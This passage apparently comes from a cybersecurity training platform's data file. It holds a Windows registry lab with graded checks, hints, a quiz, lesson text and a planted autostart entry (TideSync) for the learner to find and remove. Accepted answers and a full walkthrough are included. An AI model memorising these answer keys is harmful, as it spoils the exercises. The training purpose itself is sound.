`,module:"04-windows-101",rabbits:[{id:"officespace",title:"PC LOAD LETTER",story:"In a film from 1999, a printer shows the message PC LOAD LETTER, and three office workers later take it to a field and destroy it with a baseball bat. The message only means: put paper of the size Letter into the paper cassette.",clue:"Stop the printer service, and keep it stopped. Revenge on all printers.",when:"svc(Spooler, Disabled) || svc(Spooler, Stopped) && svc-stopped == Spooler && !svc-restarted",link:["The meaning of PC LOAD LETTER","https://en.wikipedia.org/wiki/PC_LOAD_LETTER"],clueHtml:"Stop the printer service, and keep it stopped. Revenge on all printers."},{id:"printnightmare",title:"Oops, wrong one",story:"In June 2021, researchers published an attack on the Print Spooler. They thought that the hole had just been closed. It was a different one, still open on every Windows. They deleted it within hours. That was too late.",clue:"Print something: send a file to `Out-Printer`.",when:"tried(/out-printer|^print /i)",link:["PrintNightmare","https://en.wikipedia.org/wiki/PrintNightmare"],clueHtml:"Print something: send a file to <code>Out-Printer</code>."},{id:"stuxnet",title:"The worm with a real signature",story:"Stuxnet was found in 2010. It spread through USB sticks and printers, and its drivers had valid signatures, made with keys stolen from two companies in Taiwan. Its goal were centrifuges in one single factory, behind thick walls.",clue:"Look for a driver or service with the name of the most famous worm of 2010.",when:"tried(/stuxnet/i)",link:["Stuxnet","https://en.wikipedia.org/wiki/Stuxnet"],clueHtml:"Look for a driver or service with the name of the most famous worm of 2010."}]},{schema_version:1,id:"06-registry",title:"The registry, memory of Windows",summary:"Walk through the database that holds every setting, change one safely, and read the traces that people and programs leave there.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["windows","registry","powershell","forensics"],objectives:["Find keys and values with PowerShell and the Registry Editor","Change a setting and keep a backup","Find programs that start by themselves","Read traces of what people did"],standards:{mitre_attack:["T1112","T1547.001","T1012"],nist:["SP 800-86"]},lesson:"lesson.md",desktop:{machine:"win",term:"powershell",apps:["powershell","psadmin","regedit","files","guide"],open:["powershell"],files:[{path:"C:\\Users\\mary\\AppData\\Roaming\\tsync.exe",exe:64,strings:["SHELLSCHOOL lab sample, harmless"],age:3}],registry:{"HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run":{TideSync:"C:\\Users\\mary\\AppData\\Roaming\\tsync.exe /quiet"},"HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU":{a:"cmd\\1",b:"services.msc\\1",c:"\\\\files01\\share\\1",d:"control\\1",MRUList:"cbda"},"HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\TypedPaths":{url1:"C:\\ProgramData",url2:"\\\\files01\\payroll"}}},checks:[{id:"cd",title:"The registry is a drive in PowerShell. Go to `HKCU:\\Software` and list it",type:"simulated_state",condition:`typed(/^(cd|sl|set-location|chdir|pushd|push-location) ['\\"]?hkcu:[\\\\/]software/i) && ran(Get-ChildItem)`,see:{t:"With PowerShell",id:"s-with-powershell"},near:[{k:"cmd",re:"^cd hkcu\\\\",fl:"i",html:"There must be a colon after the name of a drive: <code>cd HKCU:\\Software</code>."},{k:"cmd",re:"^cd hkcu:\\\\?\\s*$",fl:"i",html:"Good. One step deeper: <code>cd HKCU:\\Software</code>."}],hints:["Change the &quot;folder&quot; with <code>cd</code>. The drive is called <code>HKCU:</code>, with a colon.","Type <code>cd HKCU:\\Software</code>, then <code>ls</code>."],learnHtml:"In PowerShell the registry is a drive, like C:. <strong>HKCU</strong> holds the settings of the person who is signed in. Keys are like folders, so the commands are the ones you know.",answer:{cmds:["cd HKCU:\\Software","Get-ChildItem"]},titleHtml:"The registry is a drive in PowerShell. Go to <code>HKCU:\\Software</code> and list it"},{id:"own",title:"To whom is this Windows registered? Look for `RegisteredOwner`",detail:"Key: `HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion`",type:"answer_submitted",prompt:"Owner",accept:["harbourline it","harbourline"],see:{t:"Useful places",id:"s-useful-places"},near:[{k:"ans",v:"mary",html:"She uses it, but the owner is somebody else. Look for the line RegisteredOwner."},{k:"cmd",re:"^get-childitem .*windows nt",fl:"i",html:"That lists the keys below. The values are shown by <code>Get-ItemProperty</code>."}],hints:["The path has a space in &quot;Windows NT&quot;, so it needs quotes.","<code>Get-ItemProperty &#39;HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion&#39;</code>","RegisteredOwner is <strong>Harbourline IT</strong>."],learnHtml:"<strong>HKLM</strong> holds the settings of the computer. Everybody may read most of it. The values of a key are its properties, and <code>Get-ItemProperty</code> shows them.",answer:{v:"harbourline it"},titleHtml:"To whom is this Windows registered? Look for <code>RegisteredOwner</code>",detailHtml:"Key: <code>HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion</code>"},{id:"typ",title:"User Account Control is a value called `EnableLUA`. Of which type is it?",detail:"Key: `HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System`. Use `reg query`.",type:"answer_submitted",prompt:"Type",accept:["reg_dword","dword"],see:{t:"Types",id:"s-types"},near:[{k:"ans",v:"reg_sz",html:"That is for text. Look at the line with EnableLUA."},{k:"ans",v:"0x1",html:"Those are the data. The type stands in front of them."}],hints:["<code>reg query</code> and the path. No colon after HKLM here.","<code>reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System</code>","In the middle stands <strong>REG_DWORD</strong>, a number with 32 bits."],learnHtml:"Every value has a type. Switches are usually numbers: 0 is off, 1 is on. The classic program <code>reg</code> shows the type in the middle column.",answer:{v:"reg_dword"},titleHtml:"User Account Control is a value called <code>EnableLUA</code>. Of which type is it?",detailHtml:"Key: <code>HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System</code>. Use <code>reg query</code>."},{id:"ext",title:"Windows hides the ending of file names. Switch that off: set `HideFileExt` to 0",detail:"Key: `HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced`",type:"simulated_state",condition:"reg(HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced, HideFileExt, 0)",see:{t:"Traces of people",id:"s-traces-of-people"},near:[{k:"cmd",re:"hidefileext 1",fl:"i",html:"1 means: hide them. You want 0."},{k:"cmd",re:"^get-itemproperty.*advanced",fl:"i",html:"Now you see the values. To change one: <code>Set-ItemProperty</code>, the same path, then <code>HideFileExt 0</code>."}],hints:["The command is <code>Set-ItemProperty</code>: path, name, new data.","The path is <code>HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced</code>. Tab completes each part.","<code>Set-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced HideFileExt 0</code>"],learnHtml:"A file called <code>invoice.pdf.exe</code> looks like <code>invoice.pdf</code> when Windows hides the endings. That trick has worked since the year 2000. So switch the hiding off. This key belongs to Mary, and she may change it.",answer:{cmds:["Set-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced HideFileExt 0"]},titleHtml:"Windows hides the ending of file names. Switch that off: set <code>HideFileExt</code> to 0",detailHtml:"Key: <code>HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced</code>"},{id:"new",title:"Make a key `HKCU:\\Software\\Harbourline` with a value `Berth` that contains 4",type:"simulated_state",condition:"reg(HKCU\\SOFTWARE\\Harbourline, Berth, 4)",see:{t:"With PowerShell",id:"s-with-powershell"},near:[{k:"if",cond:"regkey(HKCU\\SOFTWARE\\Harbourline) && noreg(HKCU\\SOFTWARE\\Harbourline, Berth)",html:"The key is there. Now the value: <code>Set-ItemProperty HKCU:\\Software\\Harbourline Berth 4</code>."},{k:"cmd",re:"^mkdir hkcu",fl:"i",html:"That works, too. Now the value: <code>Set-ItemProperty HKCU:\\Software\\Harbourline Berth 4</code>."}],hints:["<code>New-Item</code> makes a key, as it makes a folder.","<code>New-Item HKCU:\\Software\\Harbourline</code>, then <code>Set-ItemProperty HKCU:\\Software\\Harbourline Berth 4</code>."],learnHtml:"Programs keep their settings in a key of their own, under Software. You make one in two steps: first the key, then the value in it.",answer:{cmds:["New-Item HKCU:\\Software\\Harbourline","Set-ItemProperty HKCU:\\Software\\Harbourline Berth 4"]},titleHtml:"Make a key <code>HKCU:\\Software\\Harbourline</code> with a value <code>Berth</code> that contains 4"},{id:"no",title:"Try to do the same in `HKLM:\\SOFTWARE`, without administrator rights",type:"simulated_state",condition:"pserror ~ /SecurityException/",see:{t:"One big database",id:"s-one-big-database"},near:[{k:"if",cond:"regkey(HKLM\\SOFTWARE\\Harbourline)",html:"You used the administrator window, and it worked. Now try it in the normal one."}],hints:["The same command as before, but with <code>HKLM:</code>.","<code>New-Item HKLM:\\SOFTWARE\\Harbourline</code>. The answer is: access is not allowed."],learnHtml:"HKLM is for the whole computer, so only administrators may change it. Try it in the normal window. This border is the reason why an attacker with a normal account goes for HKCU first.",answer:{cmds:["New-Item HKLM:\\SOFTWARE\\Harbourline"]},titleHtml:"Try to do the same in <code>HKLM:\\SOFTWARE</code>, without administrator rights"},{id:"soft",title:"Which version of ShipSync is installed? The key `Uninstall` lists all programs",type:"answer_submitted",prompt:"Version",accept:["2.3.0"],see:{t:"Useful places",id:"s-useful-places"},near:[{k:"ans",v:"131.0.2",html:"That is the browser. Look at the key ShipSync."}],hints:["List the keys: <code>Get-ChildItem HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall</code>.","Read the values of one: <code>Get-ItemProperty</code> and the path with <code>\\ShipSync</code> at the end.","DisplayVersion is <strong>2.3.0</strong>."],learnHtml:"Every program that was installed properly leaves a key under <strong>Uninstall</strong>, with name, version and maker. That is how tools make a list of the software on a thousand computers.",answer:{v:"2.3.0"},titleHtml:"Which version of ShipSync is installed? The key <code>Uninstall</code> lists all programs"},{id:"run",title:"Which value in Mary's `Run` key starts a program from a hidden folder?",type:"answer_submitted",prompt:"Name of the value",accept:["tidesync"],see:{t:"Starting by itself",id:"s-starting-by-itself"},near:[{k:"ans",v:"mailbox",html:"That one lives in C:\\Program Files. Look at the path of the other one."},{k:"ans",v:"tsync.exe",html:"That is the program. What is the name of the value, on the left?"},{k:"ans",v:"securityhealth",html:"That one is in HKLM and belongs to Windows. Look into HKCU."}],hints:["<code>Get-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run</code>","AppData is hidden, and every program may write there without asking.","The value <strong>TideSync</strong> starts <code>C:\\Users\\mary\\AppData\\Roaming\\tsync.exe</code>."],learnHtml:"Programs in a <strong>Run</strong> key start when the person signs in. Two of them are here. The mail program lives in <code>C:\\Program Files</code>, where it belongs. And the other one?",answer:{v:"tidesync"},titleHtml:"Which value in Mary&#39;s <code>Run</code> key starts a program from a hidden folder?"},{id:"rmrun",title:"Remove this value, and only this one",type:"simulated_state",condition:"noreg(HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run, TideSync) && reg(HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run, Mailbox)",see:{t:"With PowerShell",id:"s-with-powershell"},near:[{k:"if",cond:"noregkey(HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run)",html:"The whole key is gone, with the mail program in it. Press Reset at the top and try again with <code>Remove-ItemProperty</code>."},{k:"cmd",re:"^remove-item .*\\\\run\\s*$",fl:"i",html:"Stop! That deletes the whole key. You want <code>Remove-ItemProperty</code>, with the name TideSync at the end."}],hints:["A value is an ItemProperty. The verb for deleting is <code>Remove</code>.","<code>Remove-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run TideSync</code>"],learnHtml:"Delete only the value, not the key. If you removed the key Run, the mail program would not start any more either.",answer:{cmds:["Remove-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run TideSync"]},titleHtml:"Remove this value, and only this one"},{id:"mru",title:"Open the **Registry Editor**. What did Mary type last into the box Run (Windows+R)?",detail:"Key: `HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU`. `MRUList` gives the order.",type:"answer_submitted",prompt:"Text",accept:["\\\\files01\\share","\\\\files01\\share\\1","files01\\share"],see:{t:"Traces of people",id:"s-traces-of-people"},near:[{k:"ans",v:"cmd",html:"That is entry a. The order stands in MRUList: which letter is first?"},{k:"ans",v:"services.msc",html:"That is entry b, the second newest. Which letter is first in MRUList?"},{k:"ans",v:"cbda",html:"That is the order. The first letter is c. What does entry c say?"}],hints:["In the Registry Editor, open the arrows step by step, or paste the path into the line at the top.","MRUList is <code>cbda</code>. So the newest entry is the one with the letter c.","Entry c is <strong>\\files01\\share</strong>. The <code>\\1</code> at the end belongs to Windows."],learnHtml:"Windows remembers what people type after Windows+R. Every entry has a letter, and <strong>MRUList</strong> gives the order, the newest first. This helps to answer: what did the person do before it happened?",answer:{v:"\\\\files01\\share"},titleHtml:"Open the <strong>Registry Editor</strong>. What did Mary type last into the box Run (Windows+R)?",detailHtml:"Key: <code>HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU</code>. <code>MRUList</code> gives the order."},{id:"rdp",title:"May people use Remote Desktop on this computer? Read `fDenyTSConnections`",detail:"Key: `HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server`",type:"answer_submitted",prompt:"Yes or no",accept:["no","nein","denied"],wrong:"Read the name once more: f**Deny**TSConnections.",see:{t:"Useful places",id:"s-useful-places"},near:[{k:"ans",v:"yes",html:"Read the name once more. It asks: <em>deny</em> connections? 1 means yes, deny."}],hints:["Read the value: <code>Get-ItemProperty &#39;HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server&#39;</code>.","fDenyTSConnections is 1. Deny? Yes.","So the answer is <strong>no</strong>, nobody may connect."],learnHtml:"With <strong>Remote Desktop</strong>, somebody can work on this computer from another one. It is a favourite way in for attackers. The value is called &quot;deny connections&quot;, so read it carefully: 1 means yes, deny them.",answer:{v:"no"},titleHtml:"May people use Remote Desktop on this computer? Read <code>fDenyTSConnections</code>",detailHtml:"Key: <code>HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server</code>"},{id:"exp",title:"Export your key `HKCU\\Software\\Harbourline` to a file called `harbourline.reg`",type:"simulated_state",condition:"reg-export == HKCU\\SOFTWARE\\Harbourline",see:{t:"With reg",id:"s-with-reg"},near:[{k:"cmd",re:"reg export hkcu:",fl:"i",html:"<code>reg</code> writes the names without a colon: <code>HKCU\\Software\\Harbourline</code>."},{k:"cmd",re:"^reg export \\S+\\s*$",fl:"i",html:"It needs the name of a file as well, for example <code>harbourline.reg</code>."},{k:"if",cond:"at(/HKCU)",html:"You are still inside the registry. Give the file a full path: <code>C:\\Users\\mary\\harbourline.reg</code>."}],hints:["PowerShell has no command for this, but <code>reg export</code> does it.","<code>reg export</code>, the key without a colon, then the name of the file.","<code>reg export HKCU\\Software\\Harbourline C:\\Users\\mary\\harbourline.reg</code>"],learnHtml:"There is no undo in the registry. A <strong>.reg file</strong> is a backup of a key as plain text. Make one before every change that you are not sure about.",answer:{cmds:["reg export HKCU\\Software\\Harbourline C:\\Users\\mary\\harbourline.reg"]},titleHtml:"Export your key <code>HKCU\\Software\\Harbourline</code> to a file called <code>harbourline.reg</code>"},{id:"imp",title:"Delete the key, then bring it back from the file",type:"simulated_state",condition:"reg-import && reg(HKCU\\SOFTWARE\\Harbourline, Berth, 4) && typed(/^(remove-item|rm|ri|del|rd|reg delete|reg\\.exe delete)\\b.*harbourline/i)",see:{t:"With reg",id:"s-with-reg"},near:[{k:"if",cond:"noregkey(HKCU\\SOFTWARE\\Harbourline)",html:"It is gone. Bring it back: <code>reg import C:\\Users\\mary\\harbourline.reg</code>."}],hints:["<code>Remove-Item</code> deletes a key. <code>reg import</code> reads the file.","<code>Remove-Item HKCU:\\Software\\Harbourline</code>, then <code>reg import</code> with the file from the last task."],learnHtml:"Only a backup that you have tested is a backup. So delete the key and bring it back.",answer:{cmds:["Remove-Item HKCU:\\Software\\Harbourline","reg import C:\\Users\\mary\\harbourline.reg"]},titleHtml:"Delete the key, then bring it back from the file"}],flags:[],quiz:[{id:"q1",prompt:"What is the difference between a key and a value?",options:["A key is like a folder, a value is like a file in it","None","A key is secret","A value is always a number"],correct:0,explanation:"Keys hold other keys and values. A value has a name, a type and data.",promptHtml:"What is the difference between a key and a value?",optionsHtml:["A key is like a folder, a value is like a file in it","None","A key is secret","A value is always a number"],explHtml:"Keys hold other keys and values. A value has a name, a type and data."},{id:"q2",prompt:"Which part belongs only to the person who is signed in?",options:["HKCR","HKCC","HKLM","HKCU"],correct:3,explanation:"HKEY_CURRENT_USER. The person may change it without administrator rights. So can every program that the person starts.",promptHtml:"Which part belongs only to the person who is signed in?",optionsHtml:["HKCR","HKCC","HKLM","HKCU"],explHtml:"HKEY_CURRENT_USER. The person may change it without administrator rights. So can every program that the person starts."},{id:"q3",prompt:"Why do attackers love the `Run` keys?",options:["They cannot be read","Every program listed there starts when somebody signs in","They hold passwords","They make Windows faster"],correct:1,explanation:"One line is enough to survive a restart. In HKCU it needs no administrator rights.",promptHtml:"Why do attackers love the <code>Run</code> keys?",optionsHtml:["They cannot be read","Every program listed there starts when somebody signs in","They hold passwords","They make Windows faster"],explHtml:"One line is enough to survive a restart. In HKCU it needs no administrator rights."},{id:"q4",prompt:"What should you do before you change something in the registry?",options:["Export the key","Empty the recycle bin","Sign out","Restart"],correct:0,explanation:"There is no undo. A .reg file brings the key back in a second.",promptHtml:"What should you do before you change something in the registry?",optionsHtml:["Export the key","Empty the recycle bin","Sign out","Restart"],explHtml:"There is no undo. A .reg file brings the key back in a second."},{id:"q5",prompt:"`fDenyTSConnections` is 1. What does that mean?",options:["The setting is broken","One person is connected","Remote Desktop is allowed","Remote Desktop is forbidden"],correct:3,explanation:"The name asks: deny connections? 1 means yes. Attackers set it to 0, so it is a value worth watching.",promptHtml:"<code>fDenyTSConnections</code> is 1. What does that mean?",optionsHtml:["The setting is broken","One person is connected","Remote Desktop is allowed","Remote Desktop is forbidden"],explHtml:"The name asks: deny connections? 1 means yes. Attackers set it to 0, so it is a value worth watching."}],groups:[{title:"Look around",checks:["cd","own","typ"]},{title:"Change something",checks:["ext","new","no"]},{title:"Read the traces",checks:["soft","run","rmrun","mru","rdp"]},{title:"Safety net",checks:["exp","imp"]}],walk:`<ol>
<li><code>cd HKCU:\\Software</code>, <code>Get-ChildItem</code></li>
<li><code>Get-ItemProperty &#39;HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion&#39;</code>: Harbourline IT</li>
<li><code>reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System</code>: REG_DWORD</li>
<li><code>Set-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced HideFileExt 0</code></li>
<li><code>New-Item HKCU:\\Software\\Harbourline</code>, <code>Set-ItemProperty HKCU:\\Software\\Harbourline Berth 4</code></li>
<li><code>New-Item HKLM:\\SOFTWARE\\Harbourline</code>: not allowed</li>
<li><code>Get-ItemProperty HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\ShipSync</code>: 2.3.0</li>
<li><code>Get-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run</code>: TideSync</li>
<li><code>Remove-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run TideSync</code></li>
<li>Registry Editor, RunMRU: the list begins with c, <code>\\\\files01\\share</code></li>
<li><code>(Get-ItemProperty &#39;HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server&#39;).fDenyTSConnections</code> is 1: no</li>
<li><code>reg export HKCU\\Software\\Harbourline C:\\Users\\mary\\harbourline.reg</code></li>
<li><code>Remove-Item HKCU:\\Software\\Harbourline</code>, <code>reg import C:\\Users\\mary\\harbourline.reg</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How the registry is built</li>
<li>How to read and change it with PowerShell, <code>reg</code> and the Registry Editor</li>
<li>Where programs hide so that they start again</li>
<li>Which traces people leave behind</li>
</ul>
<h2 id="s-one-big-database">One big database</h2>
<p>Linux keeps its settings in text files under <code>/etc</code>. Windows has the <strong>registry</strong>: one database for Windows, for programs and for each person. It looks like a disk.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Is like</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Key</strong></td>
<td>a folder</td>
<td><code>HKCU\\Software\\Harbourline</code></td>
</tr>
<tr>
<td><strong>Value</strong></td>
<td>a file in it</td>
<td><code>Berth</code></td>
</tr>
<tr>
<td><strong>Data</strong></td>
<td>its content</td>
<td><code>4</code></td>
</tr>
</tbody></table></div>
<p>There are five main keys. Two of them matter most.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Short</th>
<th>Long</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><strong>HKLM</strong></td>
<td>HKEY_LOCAL_MACHINE</td>
<td>Settings of the computer. Only administrators may change them</td>
</tr>
<tr>
<td><strong>HKCU</strong></td>
<td>HKEY_CURRENT_USER</td>
<td>Settings of the person who is signed in. This person may change them</td>
</tr>
<tr>
<td>HKU</td>
<td>HKEY_USERS</td>
<td>All people who are signed in</td>
</tr>
<tr>
<td>HKCR</td>
<td>HKEY_CLASSES_ROOT</td>
<td>Which program opens which file</td>
</tr>
<tr>
<td>HKCC</td>
<td>HKEY_CURRENT_CONFIG</td>
<td>The current hardware</td>
</tr>
</tbody></table></div>
<p>On the disk, the registry is a handful of files, called <strong>hives</strong>: in <code>C:\\Windows\\System32\\config</code> (SYSTEM, SOFTWARE, SAM, SECURITY), and <code>NTUSER.DAT</code> in the folder of each person. SAM holds the password hashes of the local accounts. Not even an administrator may open that key, only the system itself.</p>
<h2 id="s-types">Types</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Type</th>
<th>PowerShell</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td>REG_SZ</td>
<td>String</td>
<td>Text</td>
</tr>
<tr>
<td>REG_EXPAND_SZ</td>
<td>ExpandString</td>
<td>Text with variables such as <code>%windir%</code></td>
</tr>
<tr>
<td>REG_DWORD</td>
<td>DWord</td>
<td>A number, often 0 for off and 1 for on</td>
</tr>
<tr>
<td>REG_QWORD</td>
<td>QWord</td>
<td>A larger number</td>
</tr>
<tr>
<td>REG_MULTI_SZ</td>
<td>MultiString</td>
<td>Several lines</td>
</tr>
<tr>
<td>REG_BINARY</td>
<td>Binary</td>
<td>Raw bytes</td>
</tr>
</tbody></table></div>
<h2 id="s-with-powershell">With PowerShell</h2>
<p><code>HKLM:</code> and <code>HKCU:</code> are drives. You move in them as on a disk.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>cd HKCU:\\Software</code></td>
<td>Go there</td>
</tr>
<tr>
<td><code>Get-ChildItem</code></td>
<td>List the keys below</td>
</tr>
<tr>
<td><code>Get-ItemProperty path</code></td>
<td>Show the values of a key</td>
</tr>
<tr>
<td><code>(Get-ItemProperty path).Name</code></td>
<td>Only the data of one value</td>
</tr>
<tr>
<td><code>Set-ItemProperty path Name data</code></td>
<td>Change a value</td>
</tr>
<tr>
<td><code>New-Item path</code></td>
<td>Make a key</td>
</tr>
<tr>
<td><code>New-ItemProperty path -Name n -Value 1 -PropertyType DWord</code></td>
<td>Make a value with a type</td>
</tr>
<tr>
<td><code>Remove-ItemProperty path Name</code></td>
<td>Delete a value</td>
</tr>
<tr>
<td><code>Remove-Item path -Recurse</code></td>
<td>Delete a key with everything below</td>
</tr>
</tbody></table></div>
<p>Paths with a space need quotes: <code>&#39;HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion&#39;</code>.</p>
<h2 id="s-with-reg">With reg</h2>
<p>The classic program works in every window, and it can export.</p>
<pre><code>reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
reg add HKCU\\Software\\Harbourline /v Berth /t REG_SZ /d 4
reg export HKCU\\Software\\Harbourline harbourline.reg
reg import harbourline.reg
</code></pre>
<p>There is no colon after HKCU here.</p>
<p><strong>There is no undo.</strong> Export the key before you change it. A .reg file is plain text, and a double-click writes it into the registry. So never open one that somebody sent you.</p>
<h2 id="s-starting-by-itself">Starting by itself</h2>
<p>Everything in these keys starts when somebody signs in:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Key</th>
<th>For</th>
</tr>
</thead>
<tbody><tr>
<td><code>HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run</code></td>
<td>Everybody. Needs administrator rights</td>
</tr>
<tr>
<td><code>HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run</code></td>
<td>This person. No special rights needed</td>
</tr>
<tr>
<td><code>...\\RunOnce</code></td>
<td>The same, but only once</td>
</tr>
</tbody></table></div>
<p>Look at the path of each program. <code>C:\\Program Files</code> is normal. <code>AppData</code>, <code>Temp</code> or <code>Users\\Public</code> deserve a second look, because everybody may write there. More hiding places come in the lab about autostart.</p>
<h2 id="s-useful-places">Useful places</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Key below <code>HKLM\\SOFTWARE\\Microsoft</code></th>
<th>Tells you</th>
</tr>
</thead>
<tbody><tr>
<td><code>Windows NT\\CurrentVersion</code></td>
<td>Version, build, owner</td>
</tr>
<tr>
<td><code>Windows\\CurrentVersion\\Uninstall</code></td>
<td>Installed programs. 32-bit programs are under <code>WOW6432Node</code></td>
</tr>
<tr>
<td><code>Windows\\CurrentVersion\\Policies\\System</code></td>
<td>User Account Control: <code>EnableLUA</code></td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Other key</th>
<th>Tells you</th>
</tr>
</thead>
<tbody><tr>
<td><code>HKLM\\SYSTEM\\CurrentControlSet\\Services</code></td>
<td>All services and drivers</td>
</tr>
<tr>
<td><code>HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server</code></td>
<td>Remote Desktop: <code>fDenyTSConnections</code>, 1 means forbidden</td>
</tr>
</tbody></table></div>
<h2 id="s-traces-of-people">Traces of people</h2>
<p>Windows remembers a lot, to be helpful. Investigators love it.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Key below <code>HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer</code></th>
<th>Remembers</th>
</tr>
</thead>
<tbody><tr>
<td><code>RunMRU</code></td>
<td>What was typed after Windows+R</td>
</tr>
<tr>
<td><code>TypedPaths</code></td>
<td>Addresses typed into the file window</td>
</tr>
<tr>
<td><code>RecentDocs</code></td>
<td>Files that were opened</td>
</tr>
<tr>
<td><code>Advanced</code></td>
<td>How the file window looks: <code>Hidden</code>, <code>HideFileExt</code></td>
</tr>
</tbody></table></div>
<p><strong>MRU</strong> means &quot;most recently used&quot;. In <code>RunMRU</code> each entry has a letter, and the value <code>MRUList</code> gives the order: <code>cbda</code> means that <code>c</code> was the last one. The <code>\\1</code> at the end belongs to Windows.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/windows/win32/sysinfo/structure-of-the-registry" target="_blank" rel="noopener noreferrer">Structure of the registry</a></li>
<li><a href="https://learn.microsoft.com/en-us/windows/win32/setupapi/run-and-runonce-registry-keys" target="_blank" rel="noopener noreferrer">Run and RunOnce keys</a></li>
<li><a href="https://attack.mitre.org/techniques/T1547/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: Registry Run Keys</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"regcleaner",title:"The tool that cleaned too much",story:"Around the year 2000, millions installed registry cleaners to make Windows faster. The effect was close to zero, but some of them deleted what programs needed. Microsoft says today that it does not support such tools.",clue:"Look for a program that promises to clean the registry.",when:"tried(/(reg(istry)?[- ]?clean|ccleaner|tune-?up)/i)",link:["Registry cleaners","https://en.wikipedia.org/wiki/Registry_cleaner"],clueHtml:"Look for a program that promises to clean the registry."},{id:"killswitch",title:"The switch that stopped WannaCry",story:"In May 2017, the worm WannaCry locked computers in 150 countries. A 22-year-old in England saw that it asked for a strange web address first. He registered it for ten dollars, and the worm stopped. He had no idea that it would.",clue:"Look for the name of the worm of May 2017 in the registry.",when:"tried(/wannacry|wcry/i)",link:["The kill switch","https://en.wikipedia.org/wiki/WannaCry_ransomware_attack"],clueHtml:"Look for the name of the worm of May 2017 in the registry."},{id:"sixtyfour",title:"Three names that make no sense",story:"64-bit programs live in System32. The folder for 32-bit programs is called SysWOW64. And 32-bit settings are in a key called WOW6432Node. All of it was done so that old programs do not notice that the world has changed.",clue:"Look for the key in which 32-bit programs keep their settings.",when:"tried(/wow6432node/i)",link:["WoW64","https://en.wikipedia.org/wiki/WoW64"],clueHtml:"Look for the key in which 32-bit programs keep their settings."}]},{schema_version:1,id:"07-accounts",title:"Users, groups and UAC",summary:"Decide who may use this laptop, and how much each of them may do. Somebody has more rights than they should.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["windows","accounts","groups","uac","passwords"],objectives:["Read accounts groups and SIDs","Explain what User Account Control does","Create disable and limit accounts","Set rules for passwords and lockout"],standards:{mitre_attack:["T1078.003","T1136.001","T1098","T1548.002","T1110"],nist:["SP 800-63B"],cwe:["CWE-250"]},lesson:"lesson.md",desktop:{machine:"win",term:"psadmin",apps:["psadmin","powershell","usersapp","guide"],open:["powershell"],users:{martin:{full:"Martin Webb",pw:"harbour2024",last:"412d",set:"700d",desc:"Left the company in October 